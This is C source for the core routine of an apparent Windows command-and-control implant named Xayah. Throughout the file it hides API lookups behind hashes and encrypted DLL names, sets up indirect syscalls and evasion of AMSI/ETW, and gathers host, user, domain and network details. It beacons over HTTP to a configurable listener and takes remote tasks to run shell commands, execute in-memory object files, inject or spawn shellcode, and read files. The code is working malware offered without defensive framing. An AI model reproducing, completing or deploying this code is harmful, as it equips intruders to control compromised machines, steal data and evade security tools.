/*
 * Xayah.c: Main agent routine
 *
 * Cycle: XayahMain -> XayahInit -> XayahMetaData -> XayahConfig -> XayahRoutine
 */
#include <Xayah.h>
#include <Win32.h>
#include <Transport.h>
#include <Package.h>
#include <Tasks.h>
#include <Memory.h>
#include <Debug.h>

/* ================================================================== */
/* XayahMain                                                           */
/* ================================================================== */

XAYAH VOID XayahMain( VOID )
{
    XDBG( "XayahMain start" );

    if ( !XayahInit() ) {
        XDBG( "XayahInit FAILED -> XayahExit" );
        XayahExit();
    }

    XDBG( "XayahInit OK" );
    XayahMetaData();
    XDBG( "XayahMetaData OK" );
    XayahConfig();
    XDBG( "XayahConfig OK" );
    XayahRoutine();
    XayahExit();
}

/* ================================================================== */
/* XayahRoutine                                                        */
/* ================================================================== */

XAYAH VOID XayahRoutine( VOID )
{
    NAMESPACE_XAYAH

    XBUFFER Response = { 0 };

    for ( ;; ) {

        /* Full metadata check-in only until the session is established. */
        if ( !Instance->Session.Connected ) {
            XDBG( "XayahRoutine: HttpSend check-in" );

            if ( !HttpSend( Instance->Config.Hosts,
                            (PXBUFFER)Instance->Session.MetaData,
                            &Response ) ) {
                XDBG( "HttpSend check-in FAILED -> SLEEP_RETRY" );
                HostFailed( &Instance->Config.Hosts );
                goto SLEEP_RETRY;
            }
            XDBG( "HttpSend check-in OK" );

            /* Response = AgentID (4 bytes LE) */
            if ( Response.Buffer && Response.Length >= 4 ) {
                UINT32 AssignedID = 0;
                MemCopy( &AssignedID, Response.Buffer, 4 );

                if ( AssignedID != 0 ) {
                    Instance->Session.AgentID   = AssignedID;
                    Instance->Session.Connected = TRUE;

                    UINT32 BeID = BITSWAP32( AssignedID );
                    MemCopy( C_PTR( U_PTR(((PXBUFFER)Instance->Session.MetaData)->Buffer) + 8 ),
                             &BeID, 4 );
                    MemCopy( C_PTR( U_PTR(((PXBUFFER)Instance->Session.TaskGet)->Buffer) + 8 ),
                             &BeID, 4 );
                }

                Instance->Win32.RtlFreeHeap( Instance->ProcessHeap, 0, Response.Buffer );
                Response.Buffer = NULL;
                Response.Length = 0;
            }

            if ( !Instance->Session.Connected )
                goto SLEEP_RETRY;
        }

        /* ---- Polling loop ---- */
        do {
            XPARSER Parser    = { 0 };
            UINT32  CommandID = 0;

            MemSet( &Response, 0, sizeof(Response) );

            if ( !HttpSend( Instance->Config.Hosts,
                            (PXBUFFER)Instance->Session.TaskGet,
                            &Response ) ) {
                HostFailed( &Instance->Config.Hosts );
                goto SLEEP_RETRY;
            }

            if ( !Response.Buffer || Response.Length < 4 )
                goto TASK_CLEANUP;

            ParserNew( &Parser, Response.Buffer, Response.Length );

            CommandID = ParseInt32( &Parser );

            if ( CommandID == XAYAH_CMD_TASKNOP )
                goto TASK_CLEANUP;

            for ( INT i = 0; i < XAYAH_MAX_TASKS; i++ ) {
                if ( !Instance->Tasks[ i ].Task ) break;
                if (  Instance->Tasks[ i ].ID == CommandID )
                    Instance->Tasks[ i ].Task( &Parser );
            }

        TASK_CLEANUP:
            ParserDestroy( &Parser );
            if ( Response.Buffer ) {
                Instance->Win32.RtlFreeHeap( Instance->ProcessHeap, 0, Response.Buffer );
                Response.Buffer = NULL;
                Response.Length = 0;
            }

            /* Obfuscated sleep: XOR-encrypts beacon image while waiting */
            XayahSleep( Instance->Sleep );

        } while ( TRUE );

    SLEEP_RETRY:
        if ( Response.Buffer ) {
            Instance->Win32.RtlFreeHeap( Instance->ProcessHeap, 0, Response.Buffer );
            Response.Buffer = NULL;
        }
        XayahSleep( Instance->Sleep );
    }
}

/* ================================================================== */
/* XayahInit: Win32 function resolution                               */
/* ================================================================== */

XAYAH BOOL XayahInit( VOID )
{
    NAMESPACE_XAYAH
    TASK_COUNTER

    XDBG( "XayahInit: start" );

    /* Kernel32 */
    Instance->Modules.Kernel32 = LdrModulePeb( HASH_KERNEL32 );
    if ( !Instance->Modules.Kernel32 ) {
        XDBG( "XayahInit: Kernel32 NULL" );
        return FALSE;
    }

    Instance->Win32.VirtualProtect        = (FN_VirtualProtect)       LdrFunction( Instance->Modules.Kernel32, HASH_VIRTUALPROTECT );
    Instance->Win32.GetComputerNameExA    = (FN_GetComputerNameExA)   LdrFunction( Instance->Modules.Kernel32, HASH_GETCOMPUTERNAMEEX );
    Instance->Win32.GetModuleFileNameA    = (FN_GetModuleFileNameA)   LdrFunction( Instance->Modules.Kernel32, HASH_GETMODULEFILENAME );
    Instance->Win32.WaitForSingleObjectEx = (FN_WaitForSingleObjectEx)LdrFunction( Instance->Modules.Kernel32, HASH_WAITFORSINGLEOBJECTEX );
    Instance->Win32.GetModuleHandleA      = (FN_GetModuleHandleA)     LdrFunction( Instance->Modules.Kernel32, HASH_GETMODULEHANDLEA );
    Instance->Win32.GetCurrentProcessId   = (FN_GetCurrentProcessId)  LdrFunction( Instance->Modules.Kernel32, HASH_GETCURRENTPROCESSID );
    XDBG( "XayahInit: Kernel32 APIs resolved" );

    /* Ntdll */
    Instance->Modules.Ntdll = LdrModulePeb( HASH_NTDLL );
    if ( !Instance->Modules.Ntdll ) {
        XDBG( "XayahInit: Ntdll NULL" );
        return FALSE;
    }

    Instance->Win32.RtlAllocateHeap        = (FN_RtlAllocateHeap)       LdrFunction( Instance->Modules.Ntdll, HASH_RTLALLOCATEHEAP );
    Instance->Win32.RtlReAllocateHeap      = (FN_RtlReAllocateHeap)     LdrFunction( Instance->Modules.Ntdll, HASH_RTLREALLOCATEHEAP );
    Instance->Win32.RtlFreeHeap            = (FN_RtlFreeHeap)           LdrFunction( Instance->Modules.Ntdll, HASH_RTLFREEHEAP );
    Instance->Win32.RtlGetVersion          = (FN_RtlGetVersion)         LdrFunction( Instance->Modules.Ntdll, HASH_RTLGETVERSION );
    Instance->Win32.LdrLoadDll             = (FN_LdrLoadDll)            LdrFunction( Instance->Modules.Ntdll, HASH_LDRLOADDLL );
    Instance->Win32.LdrGetProcedureAddress = (FN_LdrGetProcedureAddress)LdrFunction( Instance->Modules.Ntdll, HASH_LDRGETPROCEDUREADDRESS );

    if ( !Instance->Win32.RtlAllocateHeap ) {
        XDBG( "XayahInit: RtlAllocateHeap NULL" );
        return FALSE;
    }
    XDBG( "XayahInit: Ntdll APIs resolved" );

    /* ---- Indirect syscalls: resolve SSNs + gadget (FreshyCalls) ---- */
    XDBG( "XayahInit: SyscallInit..." );
    if ( !SyscallInit() ) {
        XDBG( "SyscallInit FAILED: aborting" );
        return FALSE;
    }
    XDBG( "SyscallInit OK" );

    /* ---- Evasion: sleep obfuscation, stack spoof, AMSI/ETW ---- */
    EvasionInit();

    /* Resolve process / pipe / I-O helpers from Kernel32 */
    Instance->Win32.CreatePipe       = (FN_CreatePipe)      LdrFunction( Instance->Modules.Kernel32, HASH_CREATEPIPE );
    Instance->Win32.CreateProcessA   = (FN_CreateProcessA)  LdrFunction( Instance->Modules.Kernel32, HASH_CREATEPROCESSA );
    Instance->Win32.ResumeThread     = (FN_ResumeThread)    LdrFunction( Instance->Modules.Kernel32, HASH_RESUMETHREAD );
    Instance->Win32.GetCurrentDirectoryA = (FN_GetCurrentDirectoryA)LdrFunction( Instance->Modules.Kernel32, HASH_GETCURRENTDIRECTORYA );
    Instance->Win32.SetCurrentDirectoryA = (FN_SetCurrentDirectoryA)LdrFunction( Instance->Modules.Kernel32, HASH_SETCURRENTDIRECTORYA );
    Instance->Win32.FindFirstFileA   = (FN_FindFirstFileA)  LdrFunction( Instance->Modules.Kernel32, HASH_FINDFIRSTFILEA );
    Instance->Win32.FindNextFileA    = (FN_FindNextFileA)   LdrFunction( Instance->Modules.Kernel32, HASH_FINDNEXTFILEA );
    Instance->Win32.FindClose        = (FN_FindClose)       LdrFunction( Instance->Modules.Kernel32, HASH_FINDCLOSE );
    Instance->Win32.CreateFileA      = (FN_CreateFileA)      LdrFunction( Instance->Modules.Kernel32, HASH_CREATEFILEA );
    Instance->Win32.ReadFile         = (FN_ReadFile)         LdrFunction( Instance->Modules.Kernel32, HASH_READFILE );
    Instance->Win32.CloseHandle      = (FN_CloseHandle)      LdrFunction( Instance->Modules.Kernel32, HASH_CLOSEHANDLE );
    Instance->Win32.PeekNamedPipe    = (FN_PeekNamedPipe)    LdrFunction( Instance->Modules.Kernel32, HASH_PEEKNAMEDPIPE );
    Instance->Win32.TerminateProcess = (FN_TerminateProcess) LdrFunction( Instance->Modules.Kernel32, HASH_TERMINATEPROCESS );
    Instance->Win32.LoadLibraryA     = (FN_LoadLibraryA)     LdrFunction( Instance->Modules.Kernel32, HASH_LOADLIBRARYA );
    Instance->Win32.GetProcAddress   = (FN_GetProcAddress)   LdrFunction( Instance->Modules.Kernel32, HASH_GETPROCADDRESS );
    Instance->Win32.FreeLibrary      = (FN_FreeLibrary)      LdrFunction( Instance->Modules.Kernel32, HASH_FREELIBRARY );

    /* msvcrt vsnprintf for BeaconPrintf (BOF output formatting) */
    {
        PCHAR sDll = XStrDup( XS_MSVCRT );
        if ( sDll ) {
            PVOID msvcrt = LdrModuleLoad( sDll );
            RtlSecureZeroMemory( sDll, StringLengthA( sDll ) );
            NtHeapFree( sDll );
            if ( msvcrt )
                Instance->Win32.vsnprintf =
                    (FN_vsnprintf)LdrFunction( msvcrt, HASH_VSNPRINTF );
        }
    }

    /* Advapi32: loaded via decrypted name (no plaintext DLL strings in .rdata) */
    {
        PCHAR sDll = XStrDup( XS_ADVAPI32 );
        if ( sDll ) {
            Instance->Modules.Advapi32 = LdrModuleLoad( sDll );
            RtlSecureZeroMemory( sDll, StringLengthA(sDll) );
            NtHeapFree( sDll );
        }
    }
    if ( Instance->Modules.Advapi32 ) {
        Instance->Win32.GetUserNameA        = (FN_GetUserNameA)       LdrFunction( Instance->Modules.Advapi32, HASH_GETUSERNAME );
        Instance->Win32.GetTokenInformation = (FN_GetTokenInformation)LdrFunction( Instance->Modules.Advapi32, HASH_GETTOKENINFORMATION );
    }

    /* Iphlpapi: same approach */
    {
        PCHAR sDll = XStrDup( XS_IPHLPAPI );
        if ( sDll ) {
            Instance->Modules.Iphlpapi = LdrModuleLoad( sDll );
            RtlSecureZeroMemory( sDll, StringLengthA(sDll) );
            NtHeapFree( sDll );
        }
    }
    if ( Instance->Modules.Iphlpapi )
        Instance->Win32.GetAdaptersInfo = (FN_GetAdaptersInfo)LdrFunction( Instance->Modules.Iphlpapi, HASH_GETADAPTERSINFO );

    /* WinHTTP: decrypted from XS_WINHTTP, never plaintext in shellcode */
    {
        PCHAR sDll = XStrDup( XS_WINHTTP );
        if ( sDll ) {
            Instance->Modules.WinHttp = LdrModuleLoad( sDll );
            RtlSecureZeroMemory( sDll, StringLengthA(sDll) );
            NtHeapFree( sDll );
        }
    }
    if ( !Instance->Modules.WinHttp ) return FALSE;

    Instance->Win32.WinHttpOpen              = (FN_WinHttpOpen)             LdrFunction( Instance->Modules.WinHttp, HASH_WINHTTPOPEN );
    Instance->Win32.WinHttpConnect           = (FN_WinHttpConnect)          LdrFunction( Instance->Modules.WinHttp, HASH_WINHTTPCONNECT );
    Instance->Win32.WinHttpOpenRequest       = (FN_WinHttpOpenRequest)      LdrFunction( Instance->Modules.WinHttp, HASH_WINHTTPOPENREQUEST );
    Instance->Win32.WinHttpSetOption         = (FN_WinHttpSetOption)        LdrFunction( Instance->Modules.WinHttp, HASH_WINHTTPSETOPTION );
    Instance->Win32.WinHttpSendRequest       = (FN_WinHttpSendRequest)      LdrFunction( Instance->Modules.WinHttp, HASH_WINHTTPSENDREQUEST );
    Instance->Win32.WinHttpReceiveResponse   = (FN_WinHttpReceiveResponse)  LdrFunction( Instance->Modules.WinHttp, HASH_WINHTTPRECEIVERESPONSE );
    Instance->Win32.WinHttpAddRequestHeaders = (FN_WinHttpAddRequestHeaders)LdrFunction( Instance->Modules.WinHttp, HASH_WINHTTPADDHEADERS );
    Instance->Win32.WinHttpReadData          = (FN_WinHttpReadData)         LdrFunction( Instance->Modules.WinHttp, HASH_WINHTTPREADDATA );
    Instance->Win32.WinHttpQueryDataAvailable= (FN_WinHttpQueryDataAvailable)LdrFunction( Instance->Modules.WinHttp, HASH_WINHTTPQUERYDATAAVAIL );
    Instance->Win32.WinHttpCloseHandle       = (FN_WinHttpCloseHandle)      LdrFunction( Instance->Modules.WinHttp, HASH_WINHTTPCLOSEHANDLE );

    if ( !Instance->Win32.WinHttpOpen ) {
        XDBG( "WinHttpOpen NULL -> init FAILED" );
        return FALSE;
    }

    XDBG( "XayahInit: all functions resolved" );

    /* Task dispatch table */
    TASK_ADD( XAYAH_CMD_CHECKIN,           SYMBOL( TaskCheckin ) )
    TASK_ADD( XAYAH_CMD_SLEEP,             SYMBOL( TaskSleep   ) )
    TASK_ADD( XAYAH_CMD_SHELLEX,           SYMBOL( TaskShellEx ) )
    TASK_ADD( XAYAH_CMD_SHELL,             SYMBOL( TaskShell   ) )
    TASK_ADD( XAYAH_CMD_INLINE_EXECUTE,    SYMBOL( TaskInlineExecute ) )
    TASK_ADD( XAYAH_CMD_SHELLCODE_LOAD,    SYMBOL( TaskShellcodeLoad ) )
    TASK_ADD( XAYAH_CMD_SHELLCODE_INJECT,  SYMBOL( TaskShellcodeInject ) )
    TASK_ADD( XAYAH_CMD_SHELLCODE_SPAWN,   SYMBOL( TaskShellcodeSpawn  ) )
    TASK_ADD( XAYAH_CMD_PWD,               SYMBOL( TaskPwd ) )
    TASK_ADD( XAYAH_CMD_CD,                SYMBOL( TaskCd ) )
    TASK_ADD( XAYAH_CMD_LS,                SYMBOL( TaskLs ) )
    TASK_ADD( XAYAH_CMD_CAT,               SYMBOL( TaskCat ) )
    TASK_ADD( XAYAH_CMD_EXIT,              SYMBOL( TaskExit    ) )
    TASK_ADD( 0, NULL )

    return TRUE;
}

/* ================================================================== */
/* XayahMetaData: build check-in and taskget buffers                  */
/* ================================================================== */

XAYAH VOID XayahMetaData( VOID )
{
    NAMESPACE_XAYAH

    if ( !Instance->Session.MetaData ) {
        PIP_ADAPTER_INFO   Adapter = NULL;
        RTL_OSVERSIONINFOW OsInfo  = { 0 };
        PVOID  Data    = NULL;
        DWORD  Length  = 0;
        BYTE   Flags   = 0;

        /* Pseudo-random AgentID (XOR of runtime values) */
        Instance->Session.AgentID =
            ( (UINT32)(ULONG_PTR)Instance->Teb ^ 0xDEAD1234 ) & 0x7FFFFFFF;
        if ( Instance->Session.AgentID == 0 )
            Instance->Session.AgentID = 0x1234ABCD;

        Instance->Session.MetaData = BufferNew();

        PXBUFFER Meta = (PXBUFFER)Instance->Session.MetaData;

        /*
         * Check-in format (big-endian):
         *  [size    u32] placeholder
         *  [magic   u32] XAYAH_MAGIC
         *  [agentid u32]
         *  [cmd     u32] XAYAH_CMD_CHECKIN
         *  [agentid u32] (verifier)
         *  [hostname  len+data]
         *  [username  len+data]
         *  [domain    len+data]
         *  [ip        len+data]
         *  [procpath  len+data]
         *  [pid       u32]
         *  [flags     u8]
         *  [os_major  u8]
         *  [os_minor  u8]
         *  [os_build  u32]
         */
        BufferAddInt32( Meta, 0 );
        BufferAddInt32( Meta, XAYAH_MAGIC );
        BufferAddInt32( Meta, Instance->Session.AgentID );
        BufferAddInt32( Meta, XAYAH_CMD_CHECKIN );
        BufferAddInt32( Meta, Instance->Session.AgentID );

        /* Hostname */
        Length = 0;
        if ( !Instance->Win32.GetComputerNameExA( ComputerNameNetBIOS, NULL, &Length ) ) {
            if ( ( Data = NtHeapAlloc( Length ) ) )
                Instance->Win32.GetComputerNameExA( ComputerNameNetBIOS, (LPSTR)Data, &Length );
        }
        if ( Data ) { BufferAddData( Meta, Data, Length ); }
        else        { BufferAddInt32( Meta, 0 ); }
        if ( Data ) { RtlSecureZeroMemory( Data, Length ); Instance->Win32.RtlFreeHeap( Instance->ProcessHeap, 0, Data ); Data = NULL; }

        /* Username */
        Length = 256;
        if ( ( Data = NtHeapAlloc( Length ) ) ) {
            MemSet( Data, 0, Length );
            Instance->Win32.GetUserNameA( (LPSTR)Data, &Length );
            BufferAddData( Meta, Data, Length );
            RtlSecureZeroMemory( Data, 256 );
            Instance->Win32.RtlFreeHeap( Instance->ProcessHeap, 0, Data );
            Data = NULL;
        } else {
            BufferAddInt32( Meta, 0 );
        }

        /* Domain */
        Length = 0;
        if ( !Instance->Win32.GetComputerNameExA( ComputerNameDnsDomain, NULL, &Length ) ) {
            if ( ( Data = NtHeapAlloc( Length ) ) ) {
                MemSet( Data, 0, Length );
                Instance->Win32.GetComputerNameExA( ComputerNameDnsDomain, (LPSTR)Data, &Length );
            }
        }
        if ( Data ) { BufferAddData( Meta, Data, Length ); }
        else        { BufferAddInt32( Meta, 0 ); }
        if ( Data ) { Instance->Win32.RtlFreeHeap( Instance->ProcessHeap, 0, Data ); Data = NULL; }

        /* Local IP address */
        Length = 0;
        Instance->Win32.GetAdaptersInfo( NULL, &Length );
        if ( Length > 0 && ( Adapter = (PIP_ADAPTER_INFO)NtHeapAlloc( Length ) ) ) {
            if ( Instance->Win32.GetAdaptersInfo( Adapter, &Length ) == NO_ERROR )
                BufferAddData( Meta, Adapter->IpAddressList.IpAddress.String, 16 );
            else
                BufferAddInt32( Meta, 0 );
            Instance->Win32.RtlFreeHeap( Instance->ProcessHeap, 0, Adapter );
        } else {
            BufferAddInt32( Meta, 0 );
        }

        /* Current process path */
        Length = MAX_PATH;
        if ( ( Data = NtHeapAlloc( Length ) ) ) {
            DWORD Written = Instance->Win32.GetModuleFileNameA( NULL, (LPSTR)Data, Length );
            BufferAddData( Meta, Data, Written );
            Instance->Win32.RtlFreeHeap( Instance->ProcessHeap, 0, Data );
            Data = NULL;
        } else {
            BufferAddInt32( Meta, 0 );
        }

        /* PID: via GetCurrentProcessId to avoid TEB.ClientId dependency */
        DWORD Pid = Instance->Win32.GetCurrentProcessId
                  ? Instance->Win32.GetCurrentProcessId()
                  : 0;
        BufferAddInt32( Meta, Pid );

        /* Flags */
#ifdef _WIN64
        Flags |= XAYAH_FLAG_ARCH64;
#else
        Flags |= XAYAH_FLAG_ARCH86;
#endif
        Flags = (BYTE)BITSWAP16( Flags );
        BufferAddByte( Meta, Flags );

        /* OS version */
        OsInfo.dwOSVersionInfoSize = sizeof(OsInfo);
        Instance->Win32.RtlGetVersion( &OsInfo );
        BufferAddByte(  Meta, (BYTE)OsInfo.dwMajorVersion );
        BufferAddByte(  Meta, (BYTE)OsInfo.dwMinorVersion );
        BufferAddInt32( Meta, (UINT32)OsInfo.dwBuildNumber );

        BUFFER_UPDATE_SIZE( Meta );
    }

    /* TASKGET buffer */
    if ( !Instance->Session.TaskGet ) {
        Instance->Session.TaskGet = BufferNew();
        PXBUFFER Tg = (PXBUFFER)Instance->Session.TaskGet;

        BufferAddInt32( Tg, 0 );
        BufferAddInt32( Tg, XAYAH_MAGIC );
        BufferAddInt32( Tg, Instance->Session.AgentID );
        BufferAddInt32( Tg, XAYAH_CMD_TASKGET );

        BUFFER_UPDATE_SIZE( Tg );
    }
}

/* ================================================================== */
/* XayahConfig: network configuration                                 */
/* ================================================================== */

XAYAH VOID XayahConfig( VOID )
{
    NAMESPACE_XAYAH

    Instance->Config.Hosts                = (PHOST_DATA)NtHeapAlloc( sizeof(HOST_DATA) );
    /* EDIT before build: callback listener */
    Instance->Config.Hosts->Host          = WSTRING( L"127.0.0.1" );
    Instance->Config.Hosts->Port          = 8080;
    Instance->Config.Hosts->Secure        = FALSE;
    Instance->Config.Hosts->Failed        = 0;
    Instance->Config.Hosts->Next          = NULL;
    Instance->Config.MaxRetryFailures     = 10;

    Instance->Config.Method               = WSTRING( L"POST" );

    Instance->Config.Uris                 = (LPWSTR*)NtHeapAlloc( sizeof(LPWSTR) * 2 );
    Instance->Config.Uris[ 0 ]            = WSTRING( L"/xayah" );
    Instance->Config.Uris[ 1 ]            = NULL;

    Instance->Config.Headers              = (LPWSTR*)NtHeapAlloc( sizeof(LPWSTR) * 2 );
    Instance->Config.Headers[ 0 ]         = WSTRING( L"Content-Type: application/octet-stream" );
    Instance->Config.Headers[ 1 ]         = NULL;

    Instance->Config.UserAgent            = WSTRING( L"Mozilla/5.0 (Windows NT 6.1; WOW64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/96.0.4664.110 Safari/537.36" );

    Instance->Sleep = 5000;
}

/* ================================================================== */
/* ProcessElevated                                                     */
/* ================================================================== */

XAYAH BOOL ProcessElevated( VOID )
{
    /* Simplified: returns FALSE if no elevation check is performed */
    return FALSE;
}

/* ================================================================== */
/* XayahExit                                                           */
/* ================================================================== */

XAYAH VOID XayahExit( VOID )
{
    NAMESPACE_XAYAH

    if ( Instance->Session.MetaData )
        BufferDestroy( (PXBUFFER)Instance->Session.MetaData );
    if ( Instance->Session.TaskGet )
        BufferDestroy( (PXBUFFER)Instance->Session.TaskGet );

    /* __asm__ volatile prevents GCC from eliminating the infinite loop
     * (C11: loop with no side effects = UB -> GCC optimises it away otherwise) */
    while ( TRUE ) { __asm__ volatile ( "" ); }
}
